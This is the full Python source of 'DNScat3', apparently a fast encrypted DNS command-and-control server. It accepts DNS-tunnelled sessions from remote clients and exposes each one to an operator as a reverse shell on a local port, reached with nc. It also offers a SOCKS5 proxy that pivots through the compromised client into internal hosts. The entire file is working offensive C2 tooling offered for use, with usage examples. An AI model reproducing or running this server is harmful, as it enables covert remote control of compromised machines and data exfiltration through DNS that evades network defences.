#!/usr/bin/env python3
"""
DNScat3 server — async DNS C2 server with SOCKS5 channel multiplexing.

Usage:
  sudo python3 server.py --domain 1337.codes
  sudo python3 server.py --domain 1337.codes --shell-port 4444 --socks-port 5000

Domain requirement: ≤ 10 characters (e.g. 1337.codes, t.nl, c2.io).
  Longer domains are rejected at startup — they push FQDNs past the 253-char DNS limit.

Each connected client session exposes:
  - TCP port (shell-port + N) — operator connects with nc for the shell channel
  - TCP port (socks-port + N) — SOCKS5 proxy via DNS-tunnelled channels (if --socks-port set)

Speed design:
  - Single asyncio event loop, zero blocking calls
  - EDNS0 detection: up to 3800 bytes TXT per response when client advertises 4096
  - Per-session downstream queue, one item dequeued per DNS response
  - Sliding window on upstream: accept any seq within WINDOW_SIZE of expected
  - Session idle timeout: 5 minutes
  - Downstream compression: zlib always (keeps Go client compatible)
"""

import argparse
import asyncio
import logging
import struct
import sys
import time
from dataclasses import dataclass, field
from typing import Optional

from cryptography.exceptions import InvalidTag
from dnslib import DNSRecord, RR, TXT, QTYPE, EDNS0, RCODE

import proto
import crypto as cry

logging.basicConfig(
    level=logging.INFO,
    format='[%(asctime)s] %(levelname)s  %(message)s',
    datefmt='%H:%M:%S',
)
log = logging.getLogger('dnscat3')

SESSION_TIMEOUT = 300   # seconds idle before cleanup


# ── Channel ───────────────────────────────────────────────────────────────────

@dataclass
class Channel:
    channel_id: int
    up_next:    int = 0
    up_buf:     dict = field(default_factory=dict)
    tcp_reader: Optional[asyncio.StreamReader] = None
    tcp_writer: Optional[asyncio.StreamWriter] = None
    open_ack:   Optional[asyncio.Future] = None
    closed:     bool = False
    _tasks:     list = field(default_factory=list)

    def close(self):
        self.closed = True
        if self.tcp_writer:
            try:
                self.tcp_writer.close()
            except Exception:
                pass
        for t in self._tasks:
            t.cancel()


# ── Session ───────────────────────────────────────────────────────────────────

class Session:
    def __init__(self, sid: bytes, server_priv, server_pub: bytes):
        self.sid        = sid
        self.sid_hex    = sid.hex()
        self._priv      = server_priv
        self.pub        = server_pub
        self.crypto: Optional[cry.SessionCrypto] = None

        self.channels: dict[int, Channel] = {}
        self.dn_queue:  asyncio.Queue     = asyncio.Queue()
        self.dn_seq:    int               = 0

        self.bytes_up   = 0
        self.bytes_dn   = 0
        self.packets_up = 0
        self.packets_dn = 0
        self.created    = time.time()
        self.last_seen  = time.time()
        self.closed     = False
        self._tasks:    list = []

    def tag(self) -> str:
        return self.sid_hex[:8]

    def touch(self):
        self.last_seen = time.time()

    def seal(self, client_pub: bytes):
        self.crypto = cry.SessionCrypto(cry.derive_shared_key(self._priv, client_pub))

    def get_or_create_channel(self, channel_id: int) -> Channel:
        if channel_id not in self.channels:
            self.channels[channel_id] = Channel(channel_id)
        return self.channels[channel_id]

    def queue_downstream(self, ptype: int, channel_id: int, payload: bytes):
        self.dn_queue.put_nowait((ptype, channel_id, payload))

    def dequeue_downstream(self, max_payload: int) -> Optional[tuple[int, int, bytes]]:
        if self.dn_queue.empty():
            return None
        ptype, ch_id, data = self.dn_queue.get_nowait()
        if len(data) > max_payload:
            self.dn_queue.put_nowait((ptype, ch_id, data[max_payload:]))
            data = data[:max_payload]
        return ptype, ch_id, data

    def cancel_tasks(self):
        for t in self._tasks:
            t.cancel()
        for ch in self.channels.values():
            ch.close()


# ── DNS Server ────────────────────────────────────────────────────────────────

class DNScat3Server(asyncio.DatagramProtocol):
    def __init__(self, domain: str, shell_port: int, socks_port: Optional[int] = None):
        self.domain     = domain.lower().rstrip('.') + '.'
        self.suffix     = '.' + self.domain
        self.shell_port = shell_port
        self.socks_port = socks_port
        self.sessions: dict[str, Session] = {}
        self._sess_idx  = 0
        self._transport = None

    def connection_made(self, transport):
        self._transport = transport
        log.info(f"DNS server ready  domain={self.domain}  shell-base={self.shell_port}")

    def datagram_received(self, data: bytes, addr: tuple):
        try:
            request = DNSRecord.parse(data)
        except Exception:
            return
        qname = str(request.q.qname).lower()
        if not (qname.endswith(self.suffix) or qname == self.domain):
            return
        try:
            reply = self._handle(request, qname, addr)
        except Exception as e:
            log.debug(f"handle error from {addr[0]}: {e}")
            reply = request.reply()
            reply.header.rcode = RCODE.SERVFAIL
        if reply:
            self._transport.sendto(reply.pack(), addr)

    def _detect_edns0(self, request: DNSRecord) -> int:
        """Return advertised UDP payload size from EDNS0 OPT, or 512 if absent."""
        return next((ar.rclass for ar in request.ar if ar.rtype == 41), 512)

    def _handle(self, request: DNSRecord, qname: str, addr: tuple) -> Optional[DNSRecord]:
        # Strip domain suffix
        if qname.endswith(self.suffix):
            sub = qname[:-len(self.suffix)]
        else:
            sub = qname
        sub = sub.rstrip('.')
        if not sub:
            return None

        labels = sub.split('.')
        if not labels or len(labels[0]) < proto.HDR_HEX_LEN:
            return None

        try:
            ptype, sid, seq, channel_id, payload = proto.decode_upstream(labels)
        except Exception as e:
            log.debug(f"decode error: {e}")
            return None

        sid_hex = sid.hex()
        reply   = request.reply()
        udp_len = self._detect_edns0(request)
        max_dn  = proto.MAX_DOWN_PAYLOAD if udp_len >= 4096 else proto.MAX_DOWN_PAYLOAD_SMALL

        # ── T_HELLO: session init ─────────────────────────────────────────────
        if ptype == proto.T_HELLO:
            if sid_hex not in self.sessions:
                priv, pub = cry.gen_keypair()
                sess      = Session(sid, priv, pub)
                if len(payload) >= 32:
                    sess.seal(payload[:32])
                self.sessions[sid_hex] = sess
                log.info(f"[{sess.tag()}] new session from {addr[0]}")
                asyncio.ensure_future(self._attach_shell(sess))
                if self.socks_port:
                    asyncio.ensure_future(self._attach_socks(sess))
            sess = self.sessions[sid_hex]
            raw  = proto.encode_downstream(proto.T_HELLOR, sid, 0, 0, sess.pub)
            self._add_txt(reply, request, raw)
            return reply

        sess = self.sessions.get(sid_hex)
        if not sess or sess.closed:
            return None
        sess.touch()

        # ── T_FIN ─────────────────────────────────────────────────────────────
        if ptype == proto.T_FIN:
            log.info(f"[{sess.tag()}] FIN received — session closed")
            sess.closed = True
            sess.cancel_tasks()
            return reply

        # ── T_ACK (client polling, no upstream data) ──────────────────────────
        if ptype == proto.T_ACK:
            return self._build_response(sess, sid, request, max_dn)

        # ── T_OPEN (new SOCKS5 channel from client-side socks mode) ──────────
        if ptype == proto.T_OPEN:
            if sess.crypto and payload:
                try:
                    plain = sess.crypto.decrypt(seq, channel_id, payload)
                    ch    = sess.get_or_create_channel(channel_id)
                    self._advance_upstream_control(ch, seq)
                    asyncio.ensure_future(self._connect_remote(sess, ch, plain))
                except InvalidTag:
                    log.debug(f"[{sess.tag()}] T_OPEN decrypt fail ch={channel_id}")
            return self._build_response(sess, sid, request, max_dn)

        # ── T_OPEN_ACK (client completed a server-side SOCKS open) ───────────
        if ptype == proto.T_OPEN_ACK:
            ch = sess.channels.get(channel_id)
            if ch and ch.open_ack and not ch.open_ack.done() and sess.crypto and payload:
                try:
                    plain = sess.crypto.decrypt(seq, channel_id, payload)
                    self._advance_upstream_control(ch, seq)
                    ch.open_ack.set_result(plain[0] if plain else 1)
                except InvalidTag:
                    ch.open_ack.set_result(1)
            return self._build_response(sess, sid, request, max_dn)

        # ── T_CLOSE ───────────────────────────────────────────────────────────
        if ptype == proto.T_CLOSE:
            ch = sess.channels.get(channel_id)
            if ch:
                log.info(f"[{sess.tag()}] ch={channel_id} closed by client")
                ch.close()
            return self._build_response(sess, sid, request, max_dn)

        # ── T_DATA ────────────────────────────────────────────────────────────
        if ptype == proto.T_DATA:
            self._handle_data(sess, channel_id, seq, payload)
            return self._build_response(sess, sid, request, max_dn)

        return reply

    def _handle_data(self, sess: Session, channel_id: int, seq: int, ciphertext: bytes):
        if not sess.crypto or not ciphertext:
            return
        try:
            plain = sess.crypto.decrypt(seq, channel_id, ciphertext)
        except InvalidTag:
            log.debug(f"[{sess.tag()}] DATA decrypt fail ch={channel_id} seq={seq}")
            return
        plain = proto.maybe_decompress(plain)
        sess.bytes_up   += len(plain)
        sess.packets_up += 1

        ch = sess.get_or_create_channel(channel_id)
        # Drop if outside window
        if (seq - ch.up_next) & 0xFFFF >= proto.WINDOW_SIZE:
            return

        ch.up_buf[seq] = plain
        self._drain_upstream_data(ch)

    def _advance_upstream_control(self, ch: Channel, seq: int):
        if seq == ch.up_next:
            ch.up_next = (ch.up_next + 1) & 0xFFFF
            self._drain_upstream_data(ch)

    def _drain_upstream_data(self, ch: Channel):
        while ch.up_next in ch.up_buf:
            data       = ch.up_buf.pop(ch.up_next)
            ch.up_next = (ch.up_next + 1) & 0xFFFF
            if ch.tcp_writer and not ch.tcp_writer.is_closing():
                ch.tcp_writer.write(data)
                asyncio.ensure_future(ch.tcp_writer.drain())

    def _build_response(self, sess: Session, sid: bytes,
                        request: DNSRecord, max_payload: int) -> DNSRecord:
        reply = request.reply()
        item  = sess.dequeue_downstream(max_payload)
        if item:
            ptype_dn, ch_id, data = item
            if ptype_dn in (proto.T_DATA, proto.T_OPEN, proto.T_CLOSE, proto.T_OPEN_ACK) and sess.crypto:
                # zlib only — Go client (compress/zlib) cannot decompress zstd
                plain = proto.compress_zlib(data) if ptype_dn == proto.T_DATA else data
                ct  = sess.crypto.encrypt(sess.dn_seq, ch_id, plain)
                raw = proto.encode_downstream(ptype_dn, sid, sess.dn_seq, ch_id, ct)
                sess.dn_seq      = (sess.dn_seq + 1) & 0xFFFF
                if ptype_dn == proto.T_DATA:
                    sess.bytes_dn   += len(data)
                    sess.packets_dn += 1
            else:
                # HELLOR, FIN, plaintext ACK, etc.
                raw = proto.encode_downstream(ptype_dn, sid, 0, ch_id, data)
        else:
            # Pure ACK: tell client what upstream seq we expect next
            ch0   = sess.channels.get(0)
            up_ack = ch0.up_next if ch0 else 0
            raw = proto.encode_downstream(proto.T_ACK, sid, 0, 0,
                                          struct.pack('>H', up_ack))
        self._add_txt(reply, request, raw)
        return reply

    def _add_txt(self, reply: DNSRecord, request: DNSRecord, raw: bytes):
        strings = proto.split_txt(raw)
        reply.add_answer(RR(request.q.qname, QTYPE.TXT, ttl=proto.TTL,
                            rdata=TXT(strings)))
        reply.add_ar(EDNS0(udp_len=proto.EDNS0_UDP))

    # ── Shell TCP attachment ──────────────────────────────────────────────────

    async def _attach_shell(self, sess: Session):
        port = self.shell_port + self._sess_idx
        self._sess_idx += 1
        sess.get_or_create_channel(0)

        async def _on_operator(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
            ch = sess.get_or_create_channel(0)
            ch.tcp_reader = reader
            ch.tcp_writer = writer
            log.info(f"[{sess.tag()}] operator connected on port {port}")
            try:
                while not sess.closed and not ch.closed:
                    try:
                        data = await asyncio.wait_for(reader.read(4096), timeout=30)
                    except asyncio.TimeoutError:
                        continue
                    if not data:
                        break
                    sess.queue_downstream(proto.T_DATA, 0, data)
            except (ConnectionResetError, asyncio.IncompleteReadError):
                pass
            finally:
                try:
                    writer.close()
                except Exception:
                    pass

        srv = await asyncio.start_server(_on_operator, '127.0.0.1', port)
        t   = asyncio.ensure_future(srv.serve_forever())
        sess._tasks.append(t)
        log.info(f"[{sess.tag()}] shell ready    →  nc 127.0.0.1 {port}")

    # ── SOCKS5 server-side listener ───────────────────────────────────────────

    async def _attach_socks(self, sess: Session):
        if not self.socks_port:
            return
        port = self.socks_port + (self._sess_idx - 1)

        async def _on_socks(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
            await self._handle_socks5(sess, reader, writer)

        srv = await asyncio.start_server(_on_socks, '127.0.0.1', port)
        t   = asyncio.ensure_future(srv.serve_forever())
        sess._tasks.append(t)
        log.info(f"[{sess.tag()}] SOCKS5 ready   →  proxychains 127.0.0.1:{port}")

    async def _handle_socks5(self, sess: Session,
                             reader: asyncio.StreamReader,
                             writer: asyncio.StreamWriter):
        """
        SOCKS5 on the server side: operator connects here, we open a T_OPEN
        channel to the client, and the client makes the actual TCP connection
        to the internal host. Traffic flows: operator ↔ server ↔ DNS ↔ client ↔ target.
        """
        import socket as _sock
        try:
            hdr = await asyncio.wait_for(reader.read(2), timeout=5)
            if len(hdr) < 2 or hdr[0] != 0x05:
                writer.close(); return
            await reader.read(hdr[1])   # method list
            writer.write(b'\x05\x00'); await writer.drain()

            req = await asyncio.wait_for(reader.read(4), timeout=5)
            if len(req) < 4 or req[0] != 0x05 or req[1] != 0x01:
                writer.write(b'\x05\x07\x00\x01' + b'\x00' * 6)
                await writer.drain(); writer.close(); return

            atyp = req[3]
            if atyp == proto.ATYP_IPV4:
                addr_bytes = await reader.read(4)
            elif atyp == proto.ATYP_DOMAIN:
                n          = (await reader.read(1))[0]
                raw_domain = await reader.read(n)
                addr_bytes = bytes([n]) + raw_domain
            elif atyp == proto.ATYP_IPV6:
                addr_bytes = await reader.read(16)
            else:
                writer.write(b'\x05\x08\x00\x01' + b'\x00' * 6)
                await writer.drain(); writer.close(); return

            port_bytes = await reader.read(2)

            # Allocate a channel ID for this SOCKS5 connection
            ch_id = max((k for k in sess.channels if k > 0), default=0) + 1
            ch    = Channel(ch_id)
            ch.tcp_reader = reader
            ch.tcp_writer = writer
            ch.open_ack   = asyncio.get_event_loop().create_future()
            sess.channels[ch_id] = ch

            # Ask the client to open the target-side TCP connection.
            open_pl = bytes([atyp]) + addr_bytes + port_bytes
            if sess.crypto:
                sess.queue_downstream(proto.T_OPEN, ch_id, open_pl)

            try:
                status = await asyncio.wait_for(ch.open_ack, timeout=15)
            except asyncio.TimeoutError:
                status = 2

            if ch.closed or status != 0:
                writer.write(b'\x05\x05\x00\x01' + b'\x00' * 6)
                await writer.drain(); writer.close(); return

            writer.write(b'\x05\x00\x00\x01' + b'\x00' * 6)
            await writer.drain()

            async def _socks_to_tunnel():
                while not ch.closed and not sess.closed:
                    try:
                        data = await asyncio.wait_for(reader.read(proto.MAX_DOWN_PAYLOAD), 30)
                        if not data:
                            break
                        sess.queue_downstream(proto.T_DATA, ch_id, data)
                    except (asyncio.TimeoutError, ConnectionResetError):
                        break
                ch.close()
                if not sess.closed:
                    sess.queue_downstream(proto.T_CLOSE, ch_id, b'\x00')

            await _socks_to_tunnel()
        except Exception as e:
            log.debug(f"[{sess.tag()}] socks5 error: {e}")
        finally:
            try:
                writer.close()
            except Exception:
                pass

    async def _connect_remote(self, sess: Session, ch: Channel, open_payload: bytes):
        """
        Client-initiated T_OPEN: server opens a TCP connection to the requested
        host:port and bridges it into the channel's downstream queue.
        """
        import socket as _sock
        try:
            atyp = open_payload[0]
            if atyp == proto.ATYP_IPV4:
                addr     = _sock.inet_ntoa(open_payload[1:5])
                port     = struct.unpack('>H', open_payload[5:7])[0]
            elif atyp == proto.ATYP_DOMAIN:
                n        = open_payload[1]
                addr     = open_payload[2:2 + n].decode()
                port     = struct.unpack('>H', open_payload[2 + n:4 + n])[0]
            elif atyp == proto.ATYP_IPV6:
                addr     = _sock.inet_ntop(_sock.AF_INET6, open_payload[1:17])
                port     = struct.unpack('>H', open_payload[17:19])[0]
            else:
                raise ValueError(f"unknown ATYP {atyp:#x}")

            r, w = await asyncio.wait_for(asyncio.open_connection(addr, port), timeout=10)
            ch.tcp_reader = r
            ch.tcp_writer = w
            log.info(f"[{sess.tag()}] ch={ch.channel_id} connected {addr}:{port}")
            sess.queue_downstream(proto.T_OPEN_ACK, ch.channel_id, b'\x00')

            async def _pump():
                while not ch.closed and not sess.closed:
                    try:
                        data = await asyncio.wait_for(r.read(proto.MAX_DOWN_PAYLOAD), 30)
                        if not data:
                            break
                        sess.queue_downstream(proto.T_DATA, ch.channel_id, data)
                    except (asyncio.TimeoutError, asyncio.IncompleteReadError):
                        break
                ch.close()
                if not sess.closed:
                    sess.queue_downstream(proto.T_CLOSE, ch.channel_id, b'\x00')

            t = asyncio.ensure_future(_pump())
            ch._tasks.append(t)
            sess._tasks.append(t)
        except Exception as e:
            log.info(f"[{sess.tag()}] ch={ch.channel_id} connect failed: {e}")
            sess.queue_downstream(proto.T_OPEN_ACK, ch.channel_id, b'\x02')
            ch.close()

    # ── Cleanup ───────────────────────────────────────────────────────────────

    async def _cleanup_loop(self):
        while True:
            await asyncio.sleep(30)
            now   = time.time()
            stale = [s for s in list(self.sessions.values())
                     if now - s.last_seen > SESSION_TIMEOUT or s.closed]
            for s in stale:
                log.info(f"[{s.tag()}] session expired, cleaning up")
                s.cancel_tasks()
                self.sessions.pop(s.sid_hex, None)

    def print_stats(self):
        if not self.sessions:
            return
        log.info("── active sessions ─────────────────────────────────────────")
        for s in self.sessions.values():
            age = int(time.time() - s.created)
            log.info(f"  [{s.tag()}]  "
                     f"↑{s.bytes_up // 1024}KB  ↓{s.bytes_dn // 1024}KB  "
                     f"pkts={s.packets_up}↑/{s.packets_dn}↓  "
                     f"channels={len(s.channels)}  age={age}s")


# ── Entry point ───────────────────────────────────────────────────────────────

async def run(args):
    loop = asyncio.get_event_loop()
    transport, protocol = await loop.create_datagram_endpoint(
        lambda: DNScat3Server(args.domain, args.shell_port,
                              args.socks_port),
        local_addr=(args.listen, args.port),
    )
    asyncio.ensure_future(protocol._cleanup_loop())

    async def _stats():
        while True:
            await asyncio.sleep(60)
            protocol.print_stats()

    asyncio.ensure_future(_stats())
    log.info(f"DNScat3 listening on {args.listen}:{args.port}  (domain={args.domain})")
    try:
        await asyncio.Event().wait()
    finally:
        transport.close()


def main():
    ap = argparse.ArgumentParser(
        description='DNScat3 — fast encrypted DNS C2 server',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Domain requirement: ≤ 10 characters (e.g. 1337.codes, t.nl, c2.io).

Examples:
  sudo python3 server.py --domain 1337.codes
  sudo python3 server.py --domain 1337.codes --shell-port 4444 --socks-port 5000
  python3 server.py --domain 1337.codes --port 5353   # no root needed
        """,
    )
    ap.add_argument('--domain',     required=True,
                    help='DNS tunnel domain ≤ 10 chars  (NS record must point here)')
    ap.add_argument('--port',       type=int, default=53,
                    help='UDP port to bind  (default 53, needs root or CAP_NET_BIND_SERVICE)')
    ap.add_argument('--listen',     default='0.0.0.0',
                    help='Bind address  (default 0.0.0.0)')
    ap.add_argument('--shell-port', type=int, default=4444,
                    help='Base TCP port for shell sessions  (default 4444)')
    ap.add_argument('--socks-port', type=int, default=None,
                    help='Base TCP port for SOCKS5 proxy  (optional)')
    ap.add_argument('--debug',      action='store_true',
                    help='Enable verbose debug logging')
    args = ap.parse_args()
    if args.debug:
        logging.getLogger().setLevel(logging.DEBUG)
    try:
        proto.validate_domain(args.domain)
    except ValueError as e:
        print(f"error: {e}", file=sys.stderr)
        sys.exit(1)
    asyncio.run(run(args))


if __name__ == '__main__':
    main()
